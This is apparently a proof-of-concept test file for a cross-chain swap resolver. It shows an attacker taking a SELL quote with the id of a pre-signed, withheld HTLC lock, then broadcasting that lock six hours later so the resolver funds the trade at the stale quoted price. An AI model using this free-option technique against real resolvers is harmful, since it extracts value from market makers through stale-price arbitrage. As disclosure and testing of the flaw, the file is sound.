// SELL free option: a quote is honoured long after its signed validUntil, and the first lock can be
// pre-signed and withheld. onTake / the tick loop gate on validUntil + orderLockWindowSeconds
// (120 s here, 20 min with the protocol default). The attacker TAKEs within the window with the id
// of a lock it has signed but not broadcast, then decides up to the lock's own expiry whether to
// publish it — a free option on ROOT/ETH granted by every quote.
import { test } from "node:test";
import assert from "node:assert/strict";
import { setup, freshIce, iceCore, newSecret, untilTaken, sleep, ROOT, fmt, randomEvm } from "./lib.mjs";

test("the resolver funds a SELL 6 h after the quote expired, at the stale price", async () => {
  const env = await setup();
  try {
    const { core, chain } = await iceCore();
    const att = await freshIce();
    const key = core.keyFromSeed(chain, att.seed);
    const userEvm = randomEvm();
    const rootAmount = 1000n * ROOT;
    const s = newSecret();
    const r = await env.request({ side: "sell", rootAmount, userIce: att.address, userEvm, hashLock: s.hashLock });
    const q = await env.waitQuote(r.request.id);
    assert.ok(q);
    const delayBlocks = 2700; // 6 h
    const expiryHeight = env.ice.state.height + delayBlocks + 3600;
    const signed = core.htlcLock(chain, key, 1n, {}, { recipient: env.resolverIce, amount: rootAmount, hashLock: s.hashLock, expiryHeight });
    await env.take(r.boardSecret, r.request, q, signed.lockId); // TAKE now, lock withheld
    assert.ok(await untilTaken(env, r.request.id));
    await env.advance(6 * 3600);
    env.ice.mine(delayBlocks);
    for (let i = 0; i < 2; i++) await env.resolver.tick();
    assert.equal((await env.evm.locks()).length, 0, "nothing locked while the lock stays unsent");
    // Price moved the attacker's way; it broadcasts the 6-hour-old lock.
    env.ice.setBalance(att.address, rootAmount + 2n * ROOT);
    const res = await fetch(`${env.ice.url}/transaction/submit`, { method: "POST", body: JSON.stringify({ transactions: [{ signed_transaction: signed.bytes }] }) });
    assert.equal(res.status, 200);
    env.ice.mine(3);
    for (let i = 0; i < 3; i++) { await env.resolver.tick(); await sleep(120); }
    const locks = await env.evm.locks({ sender: env.resolverEvm });
    assert.equal(locks.length, 1, "resolver funded the stale quote");
    assert.equal(locks[0].amount, BigInt(q.tokenAmount), "at the price quoted 6 h earlier");
    console.log(`quote validUntil ${q.validUntil}; resolver locked ${fmt(locks[0].amount)} ETH 21600s later`);
  } finally {
    await env.close();
  }
});
